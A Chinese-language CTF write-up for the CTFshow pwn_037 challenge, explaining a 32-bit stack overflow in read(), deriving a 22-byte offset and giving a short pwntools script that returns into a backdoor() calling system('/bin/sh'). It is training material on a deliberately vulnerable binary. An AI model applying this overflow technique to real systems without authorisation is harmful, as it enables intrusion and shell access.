---
title: "CTFshow PWN 入门 pwn_037（栈溢出 ret2text / backdoor）"
date: "2026-12-06"
category: "Pwn"
platform: "CTFshow"
tags: ["Pwn", "栈溢出", "ret2text", "32位"]
summary: "利用 read 读入长度大于缓冲区造成的栈溢出（offset = 22），覆盖返回地址跳转至 backdoor() 执行 system(\"/bin/sh\")。"
attachments:
  - file: "files/pwn"
    title: "题目附件 pwn"
    note: "ELF 可执行文件"
  - file: "files/exp.py"
    title: "EXP 脚本"
    note: "pwntools 解题脚本"
---

## 题目信息

- **题目名称**：`pwn_037`
- **题目来源**：CTFshow — PWN — 入门（`03_栈溢出`）
- **目标**：利用 `read()` 造成的栈溢出覆盖返回地址，跳转至后门函数 `backdoor()` 获取 shell。

使用 `checksec pwn` 查看程序架构与保护机制：

![checksec 检查结果](/assets/posts/ctfshow-pwn-037/checksec.jpg)

- `Arch: i386-32-little`：32 位小端序 ELF 可执行文件，栈上寄存器与返回地址均为 4 字节。
- `Stack: No canary found`：未开启 Canary 栈保护，可直接覆盖栈帧。
- `NX: NX enabled`：开启了栈不可执行保护，但本题有现成后门函数，直接 `ret2text` 即可，无需写 shellcode。
- `PIE: No PIE (0x8048000)`：未开启地址随机化，代码段函数地址固定。
- `Stripped: No`：保留符号表，便于在 IDA 中直接定位函数名。

## 解题步骤

### 1. 静态分析：定位溢出点 `ctfshow()`

在 IDA 中查看输入函数 `ctfshow()` 的反编译伪代码：

![ctfshow 反编译伪代码](/assets/posts/ctfshow-pwn-037/ctfshow-ida.png)

```c
ssize_t ctfshow()
{
  _BYTE buf[14]; // [esp+6h] [ebp-12h] BYREF

  return read(fd: 0, buf, nbytes: 0x32u);
}
```

缓冲区 `buf` 仅分配了 14 字节，但 `read(0, buf, 0x32u)` 允许从标准输入读取最多 `0x32`（50）字节，可写入长度远大于栈上缓冲区大小，存在栈溢出漏洞。

### 2. 后门函数分析：`backdoor()`

在 IDA 反汇编视图中查看后门函数 `backdoor`：

![backdoor 反汇编与起始地址 0x08048521](/assets/posts/ctfshow-pwn-037/backdoor-disasm.png)

- `backdoor` 起始地址为 `.text:08048521`（即 `win = 0x08048521`）；
- 函数内部加载字符串 `"/bin/sh"` 作为参数并调用 `_system`，即执行 `system("/bin/sh")` 获取交互式 shell。

### 3. 推导栈帧偏移（`offset = 22`）

结合 `ctfshow()` 伪代码注释 `_BYTE buf[14]; // [esp+6h] [ebp-12h] BYREF`：

- 缓冲区 `buf` 起始位置距离当前栈帧基址 `ebp` 为 `0x12` 字节（即 `1 × 16 + 2 = 18` 字节）；
- 程序为 32 位（`i386-32-little`），栈上保存的旧 `ebp`（Saved EBP）占 `4` 字节；
- 紧接在 Saved EBP 之后即为函数返回地址（Return Address）。

因此，覆盖到返回地址所需的总填充长度为：

`offset = 0x12 + 4 = 18 + 4 = 22` 字节。

而 `read` 最多允许读入 `50` 字节，本次 Payload 总长为 `22 + 4 = 26` 字节，完全在可写入范围内。

### 4. EXP 脚本

先填充 22 字节 `'a'` 覆盖 `buf` 与 Saved EBP，再拼接小端序的 `backdoor` 地址 `p32(0x08048521)` 覆盖返回地址：

```python
from pwn import *

offset = 22
win = 0x08048521

p = process('./pwn')
payload = b'a' * offset + p32(win)
p.sendline(payload)
p.interactive()
```

打远程靶机时，只需将 `process('./pwn')` 替换为 `remote(host, port)` 即可拿到 shell。

## 复盘

- 与上一题 `pwn_036` 相比，本题开启了 `NX enabled`（栈不可执行），但由于存在现成的 `backdoor()`（`system("/bin/sh")`）且 `No PIE` + `No Canary`，依然可以直接通过 `ret2text` 解决。
- 使用 `read()` 等带长度上限的函数时，除了计算 `offset`，还要顺手核对 `offset + 4`（Payload 长度）是否小于 `read` 的 `nbytes` 上限（本题 `26 <= 50`，满足条件）。
